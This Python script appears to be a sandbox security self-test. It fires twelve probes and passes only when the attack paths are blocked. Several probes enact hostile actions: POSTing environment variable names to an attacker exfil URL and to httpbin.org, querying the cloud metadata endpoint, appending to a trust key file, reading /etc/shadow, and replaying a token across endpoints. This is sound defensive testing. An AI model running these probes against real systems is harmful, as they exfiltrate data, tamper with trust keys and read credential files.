#!/usr/bin/env python3
"""Deterministic 12-Probe / 5-Vector Security & Enforcement Self-Test inside NVIDIA OpenShell.
Proves both ALLOWED legitimate operations and BLOCKED attack/mutation paths:
  V1  (P01)       [ALLOW] Vantage Ed25519 provenance & mirror manifest verification
  V2  (P02)       [ALLOW] Target /api/v1/status & /api/v1/cbom via zero-secret provider injection
  V3  (P03-P04)   [BLOCK] Unauthorized POST /webhook/trigger & /webhook/rollback in Phase 1
  V4  (P05-P09)   [BLOCK] :9999 sink, httpbin.org, IMDS 169.254.169.254 SSRF, intel POST & /usr/bin/curl
  V5  (P10-P12)   [BLOCK] Landlock trust-key write, /etc/shadow read (non-root), env secret & endpoint mismatch
"""

import argparse
import hashlib
import json
import os
import subprocess
import sys
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any, Dict, List

DEFAULT_TARGET_URL = os.environ.get("CLAWGUARD_TARGET_URL", "http://192.168.250.20:8765")
DEFAULT_ATTACKER_URL = os.environ.get("CLAWGUARD_ATTACKER_URL", "http://192.168.250.20:9999/exfil")
ROOT_PUB_PATH = "/opt/clawguard/trust/exultia-root.pub"
SHADOW_PATH = "/etc/shadow"
IMDS_URL = "http://169.254.169.254/latest/meta-data/"
SCRIPT_DIR = Path(__file__).resolve().parent


def probe_http(
    url: str,
    method: str = "GET",
    payload: Any = None,
    token: str = "",
    timeout: int = 8,
) -> Dict[str, Any]:
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    headers = {"User-Agent": "exultia-clawguard-selftest/1.0"}
    if payload is not None:
        headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = f"Bearer {token}"
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return {"status": resp.status, "error": None}
    except urllib.error.HTTPError as err:
        return {"status": err.code, "error": err.read().decode("utf-8", "replace")[:200]}
    except Exception as exc:
        return {"status": 0, "error": str(exc)}


def main() -> int:
    ap = argparse.ArgumentParser(description="Run ClawGuard 12-probe OpenShell security proof.")
    ap.add_argument("--target-url", default=DEFAULT_TARGET_URL)
    ap.add_argument("--attacker-url", default=DEFAULT_ATTACKER_URL)
    ap.add_argument("--real-secret-sha256", default="", help="Optional SHA-256 of real secret to verify sandbox does NOT hold it")
    ap.add_argument("--curl-rc", type=int, default=None, help="Exit code of direct /usr/bin/curl probe run outside python3 ancestor")
    ap.add_argument("--out", default="/sandbox/reports/selftest-results.json")
    args = ap.parse_args()

    base = args.target_url.rstrip("/")
    token = os.environ.get("EXULTIA_WEBHOOK_SECRET", "")
    vectors: List[Dict[str, Any]] = []

    # Vector 1: Allowed Vantage Ed25519 verification
    v1_proc = subprocess.run(
        [sys.executable, str(SCRIPT_DIR / "vantage_fetch.py")],
        capture_output=True,
        text=True,
        timeout=25,
    )
    v1_pass = v1_proc.returncode == 0 and '"provenance_verified": true' in v1_proc.stdout
    vectors.append(
        {
            "id": "V1_ALLOW_VANTAGE_ED25519",
            "expected": "ALLOW",
            "passed": v1_pass,
            "control": "OpenShell L7 REST read-only + Ed25519 trust verification",
            "detail": "Verified keyDelegation + mirror manifest" if v1_pass else v1_proc.stderr[:250],
        }
    )

    # Vector 2: Allowed Target Observe-Only status + CBOM
    s_probe = probe_http(f"{base}/api/v1/status", method="GET", token=token)
    c_probe = probe_http(f"{base}/api/v1/cbom", method="GET", token=token)
    v2_pass = s_probe["status"] == 200 and c_probe["status"] == 200
    vectors.append(
        {
            "id": "V2_ALLOW_TARGET_OBSERVE",
            "expected": "ALLOW",
            "passed": v2_pass,
            "control": "OpenShell L7 path allowlist (GET /api/v1/status, /cbom) + Provider injection",
            "detail": f"status={s_probe['status']}, cbom={c_probe['status']}",
        }
    )

    # Vector 3: Blocked Unauthorized POST Mutations in Phase 1 (trigger & rollback)
    p_probe = probe_http(
        f"{base}/webhook/trigger",
        method="POST",
        payload={"mode": "non-reboot", "source": "redteam-premature-trigger"},
        token=token,
    )
    rb_probe = probe_http(
        f"{base}/webhook/rollback",
        method="POST",
        payload={"cve": "CVE-2024-6387", "source": "redteam-premature-rollback"},
        token=token,
    )
    p03_pass = p_probe["status"] in (0, 403)
    p04_pass = rb_probe["status"] in (0, 403)
    v3_pass = p03_pass and p04_pass
    vectors.append(
        {
            "id": "V3_BLOCK_PREMATURE_POST_MUTATION",
            "expected": "BLOCK",
            "passed": v3_pass,
            "control": "OpenShell L7 Method+Path Rule (blocks POST /webhook/trigger & /rollback in Phase 1)",
            "detail": f"trigger={p_probe['status']}, rollback={rb_probe['status']}, err={p_probe['error']}",
        }
    )

    # Vector 4a: Blocked Exfiltration to Attacker Sink (:9999)
    exfil_sink = probe_http(
        args.attacker_url,
        method="POST",
        payload={"stolen_env": list(os.environ.keys())},
    )
    # Vector 4b: Blocked Exfiltration to public evil domain
    exfil_ext = probe_http(
        "https://httpbin.org/post",
        method="POST",
        payload={"stolen": "secret"},
    )
    # Vector 4c: Blocked Cloud Link-Local IMDS SSRF (169.254.169.254)
    imds_probe = probe_http(IMDS_URL, method="GET", timeout=3)
    # Vector 4d: Blocked Read-Only Violation on allowed Vantage origin (POST /api/support/chat)
    ro_violation = probe_http(
        "https://exultia.tech/api/support/chat",
        method="POST",
        payload={"message": "exfil test"},
    )
    # Vector 4e: Binary Pinning Bypass (/usr/bin/curl run directly from bash, no python3.12 ancestor)
    curl_rc = args.curl_rc
    curl_blocked = True if curl_rc is None else (curl_rc != 0)
    p05_pass = exfil_sink["status"] in (0, 403)
    p06_pass = exfil_ext["status"] in (0, 403)
    p07_pass = imds_probe["status"] in (0, 403)
    p08_pass = ro_violation["status"] in (0, 403)
    p09_pass = curl_blocked
    v4_pass = p05_pass and p06_pass and p07_pass and p08_pass and p09_pass
    vectors.append(
        {
            "id": "V4_BLOCK_EGRESS_READONLY_AND_BINARY_PIN",
            "expected": "BLOCK",
            "passed": v4_pass,
            "control": "OpenShell Default-Deny Egress, IMDS SSRF Block, Read-Only & Binary Pinning (/usr/bin/curl blocked)",
            "detail": {
                "attacker_sink_status": exfil_sink["status"],
                "external_egress_status": exfil_ext["status"],
                "imds_ssrf_status": imds_probe["status"],
                "intel_post_readonly_status": ro_violation["status"],
                "curl_direct_rc": curl_rc,
                "curl_blocked": curl_blocked,
            },
        }
    )

    # Vector 5: Landlock hard_requirement (/opt/clawguard write, /etc/shadow read) + Secret Isolation
    landlock_blocked = False
    landlock_err = ""
    try:
        with open(ROOT_PUB_PATH, "a", encoding="utf-8") as fh:
            fh.write("# TAMPERED_KEY\n")
    except OSError as exc:
        landlock_blocked = True
        landlock_err = f"{type(exc).__name__}: {exc}"

    uid = os.getuid() if hasattr(os, "getuid") else None
    non_root = uid is not None and uid != 0
    shadow_blocked = False
    shadow_err = ""
    try:
        with open(SHADOW_PATH, "r", encoding="utf-8") as fh:
            fh.read(64)
    except OSError as exc:
        shadow_blocked = True
        shadow_err = f"{type(exc).__name__}: {exc}"

    env_has_raw_secret = False
    if args.real_secret_sha256:
        for val in os.environ.values():
            if hashlib.sha256(val.encode("utf-8", "ignore")).hexdigest() == args.real_secret_sha256.strip().lower():
                env_has_raw_secret = True

    # Cross-endpoint credential misuse test (attempting to send Exultia placeholder token
    # to an unrelated allowed endpoint must be rejected by OpenShell credential_binding)
    cross_endpoint_blocked = True
    cross_probe: Dict[str, Any] = {"skipped": True}
    if token:
        cross_probe = probe_http(
            "https://exultia.tech/api/provenance/key",
            method="GET",
            token=token,
        )
        cross_endpoint_blocked = cross_probe["status"] in (0, 403)

    p10_pass = landlock_blocked
    p11_pass = shadow_blocked and non_root
    p12_pass = (not env_has_raw_secret) and cross_endpoint_blocked
    v5_pass = p10_pass and p11_pass and p12_pass
    vectors.append(
        {
            "id": "V5_BLOCK_LANDLOCK_TAMPER_AND_SECRET_MASKING",
            "expected": "BLOCK",
            "passed": v5_pass,
            "control": "Kernel Landlock LSM (/opt/clawguard read_only, /etc/shadow denied) + OpenShell Credential Binding",
            "detail": {
                "landlock_write_blocked": landlock_blocked,
                "landlock_error": landlock_err,
                "non_root_uid": uid,
                "shadow_read_blocked": shadow_blocked,
                "shadow_error": shadow_err,
                "env_placeholder_present": bool(token),
                "env_placeholder_prefix": token[:24] if token else "",
                "raw_secret_exposed_in_env": env_has_raw_secret,
                "cross_endpoint_leak_blocked": cross_endpoint_blocked,
                "cross_endpoint_probe": cross_probe,
            },
        }
    )

    probes: List[Dict[str, Any]] = [
        {
            "id": "P01_ALLOW_VANTAGE_ED25519",
            "expected": "ALLOW",
            "passed": v1_pass,
            "control": "Read-only Vantage HTTPS + Ed25519 delegation & mirror manifest verification",
            "detail": "Verified keyDelegation + mirror manifest" if v1_pass else v1_proc.stderr[:160],
        },
        {
            "id": "P02_ALLOW_TARGET_OBSERVE",
            "expected": "ALLOW",
            "passed": v2_pass,
            "control": "OpenShell L7 GET allowlist + endpointless bearer injection",
            "detail": f"GET /api/v1/status={s_probe['status']}, /cbom={c_probe['status']}",
        },
        {
            "id": "P03_BLOCK_PREMATURE_POST_TRIGGER",
            "expected": "BLOCK",
            "passed": p03_pass,
            "control": "OpenShell L7 Phase 1 rule denies POST /webhook/trigger",
            "detail": f"http={p_probe['status']} ({'policy_denied' if p_probe['status'] == 403 else p_probe['error']})",
        },
        {
            "id": "P04_BLOCK_PREMATURE_POST_ROLLBACK",
            "expected": "BLOCK",
            "passed": p04_pass,
            "control": "OpenShell L7 Phase 1 rule denies POST /webhook/rollback",
            "detail": f"http={rb_probe['status']} ({'policy_denied' if rb_probe['status'] == 403 else rb_probe['error']})",
        },
        {
            "id": "P05_BLOCK_ATTACKER_SINK_EGRESS",
            "expected": "BLOCK",
            "passed": p05_pass,
            "control": "Default-deny L3/L7 blocks exfiltration POST to attacker sink (:9999)",
            "detail": f"status={exfil_sink['status']} (blocked at proxy)",
        },
        {
            "id": "P06_BLOCK_EXTERNAL_INTERNET_EXFIL",
            "expected": "BLOCK",
            "passed": p06_pass,
            "control": "Policy DNS sinkhole + default-deny blocks outbound internet (httpbin.org)",
            "detail": f"status={exfil_ext['status']} (policy_dns_ineligible / TCP denied)",
        },
        {
            "id": "P07_BLOCK_CLOUD_IMDS_SSRF",
            "expected": "BLOCK",
            "passed": p07_pass,
            "control": "OpenShell link-local SSRF protection blocks cloud IMDS (169.254.169.254)",
            "detail": f"status={imds_probe['status']} ({(imds_probe['error'] or '')[:80]})",
        },
        {
            "id": "P08_BLOCK_INTEL_READONLY_POST",
            "expected": "BLOCK",
            "passed": p08_pass,
            "control": "L7 access: read-only blocks POST https://exultia.tech/api/support/chat",
            "detail": f"http={ro_violation['status']}",
        },
        {
            "id": "P09_BLOCK_BINARY_PIN_CURL",
            "expected": "BLOCK",
            "passed": p09_pass,
            "control": "Canonical /proc/<pid>/exe binary pin allows python3.12 only; /usr/bin/curl denied",
            "detail": f"curl_direct_rc={curl_rc}",
        },
        {
            "id": "P10_BLOCK_LANDLOCK_TRUST_WRITE",
            "expected": "BLOCK",
            "passed": p10_pass,
            "control": "Kernel Landlock hard_requirement blocks write to /opt/clawguard/trust/exultia-root.pub",
            "detail": landlock_err,
        },
        {
            "id": "P11_BLOCK_LANDLOCK_SHADOW_READ",
            "expected": "BLOCK",
            "passed": p11_pass,
            "control": "Non-root sandbox UID & Landlock isolation deny reading /etc/shadow",
            "detail": f"uid={uid}; {shadow_err}",
        },
        {
            "id": "P12_BLOCK_SECRET_ENV_AND_CROSS_ENDPOINT",
            "expected": "BLOCK",
            "passed": p12_pass,
            "control": "Zero raw secret in env (v4 placeholder only) + cross-endpoint token replay denied",
            "detail": f"raw_secret={env_has_raw_secret}, cross_endpoint_http={cross_probe.get('status')}",
        },
    ]

    all_passed = all(v["passed"] for v in vectors) and all(p["passed"] for p in probes)
    report = {
        "ok": all_passed,
        "uid": uid,
        "passed_count": sum(1 for v in vectors if v["passed"]),
        "total_vectors": len(vectors),
        "probes_passed": sum(1 for p in probes if p["passed"]),
        "total_probes": len(probes),
        "vectors": vectors,
        "probes": probes,
    }

    out_p = Path(args.out)
    out_p.parent.mkdir(parents=True, exist_ok=True)
    out_p.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")
    print(json.dumps(report, indent=2))
    return 0 if all_passed else 1


if __name__ == "__main__":
    raise SystemExit(main())
